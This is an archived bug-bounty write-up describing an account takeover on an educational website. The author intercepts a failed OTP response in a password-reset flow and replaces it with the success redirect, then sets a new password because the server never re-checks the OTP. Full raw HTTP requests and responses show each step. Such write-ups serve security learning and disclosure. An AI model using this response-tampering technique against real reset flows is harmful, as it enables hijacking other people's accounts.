# Account takover via forget password

- **Source URL:** https://medium.com/@amirreza.marzban/account-takover-via-forget-password-4ec6514f29ee?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20241117163001/https://medium.com/@amirreza.marzban/account-takover-via-forget-password-4ec6514f29ee
- **Fetched:** 2026-12-24
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7880 (id 7880)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Account takover via forget password

Hi guys,

Today I want you to share my one of account takeovers in an educational websites which had over 10k users.

If this article is supported, I will share more interesting vulnerabilities for you guys.❤️

Let’s get to the point …

This is the **correct OTP** which I sent to test the response and I captured it with burp👇

The request:

```
POST /collegians/sms_code_validate HTTP/2
Host: vulnerablewebsite.com
Cookie: vulnerablewebsite_session=thesession
XSRF-TOKEN=xsrftoken
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:132.0) Gecko/20100101 Firefox/132.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 101
Origin: https://vulnerablewebsite
Dnt: 1
Referer: https://vulnerablewebsite.com/collegians/forget_password
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
_token=NPe4bndjMgJQtWfELILsS8haeHOrOSRIQL1K86bK&collegian_mobile=mynumber&collegian_smsCode=180787
```
The response:

```
HTTP/2 302 Found
Server: nginx
Date: Sat, 16 Nov 2024 16:06:41 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: private, must-revalidate
Pragma: no-cache
Expires: -1
Vary: Accept-Encoding,User-Agent
Set-Cookie: XSRF-TOKEN=xsrftoken
Set-Cookie: vulnerablewebsite_session=thesession
Strict-Transport-Security: max-age=31536000; includeSubDomains
Location: https://vulnerablewebsite.com/collegians/create_password
<!DOCTYPE html>
<html>
    <head>
        <meta charset="UTF-8" />
        <meta http-equiv="refresh" content="0;url='https://vulnerablewebsite/collegians/create_password'" />
        <title>Redirecting to https://vulnerablewebsite.com/collegians/create_password</title>
    </head>
    <body>
        Redirecting to <a href="https://vulnerablewebsite.com/collegians/create_password">https://vulnerablewebsite.com/collegians/create_password</a>.
    </body>
</html>
```
And when I send the **wrong OTP** I got this response:

```
HTTP/2 302 Found
Server: nginx
Date: Sat, 16 Nov 2024 16:07:12 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: private, must-revalidate
Pragma: no-cache
Expires: -1
Vary: Accept-Encoding,User-Agent
Set-Cookie: XSRF-TOKEN=xsrftoken
Set-Cookie: vulnerablewebsite_session=thesession
Strict-Transport-Security: max-age=31536000; includeSubDomains
Location: https://vulnerablewebsite.com/collegians/forget_password
<!DOCTYPE html>
<html>
    <head>
        <meta charset="UTF-8" />
        <meta http-equiv="refresh" content="0;url='https://vulnerablewebsite.com/collegians/forget_password'" />
        <title>Redirecting to https://vulnerablewebsite.com/collegians/forget_password</title>
    </head>
    <body>
        Redirecting to <a href="https://vulnerablewebsite.com/collegians/forget_password">https://vulnerablewebsite.com/collegians/forget_password</a>.
    </body>
</html>
```
The important point of these two requests is **Location Header and the body.**

The correct OTP leads us to create\_password path which is:

```
Location: https://vulnerablewebsite.com/collegians/create_password
<!DOCTYPE html>
<html>
    <head>
        <meta charset="UTF-8" />
        <meta http-equiv="refresh" content="0;url='https://vulnerablewebsite/collegians/create_password'" />
        <title>Redirecting to https://vulnerablewebsite.com/collegians/create_password</title>
    </head>
    <body>
        Redirecting to <a href="https://vulnerablewebsite.com/collegians/create_password">https://vulnerablewebsite.com/collegians/create_password</a>.
    </body>
</html>
```
Now in this part, I intercepted the response with burp and replaced the correct form instead of wrong form and the website led me to a page which I had to set my new password !!

I set my new password in the opening page and this request sent to server:

```
POST /collegians/create_password HTTP/2
Host: vulnerablewebsite.com
Cookie: vulnerablewebsite_session=thesession
XSRF-TOKEN=xsrftoken
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:132.0) Gecko/20100101 Firefox/132.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 114
Origin: https://vulnerablewebsite.com
Dnt: 1
Referer: https://vulnerablewebsite.com/collegians/create_password
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
_token=NPe4bndjMgJQtWfELILsS8haeHOrOSRIQL1K86bK&newPassword=test1234&newPassword_confirmation=test1234&remember=on
```
And **Booom!** I could go to my dashboard and password has changed !!

If in ***POST /collegians/create\_password*** request, the OTP code check twice in backend, It would be fine ! but … :))

and finally I could take over the account.

I hope you guys like it ❤️
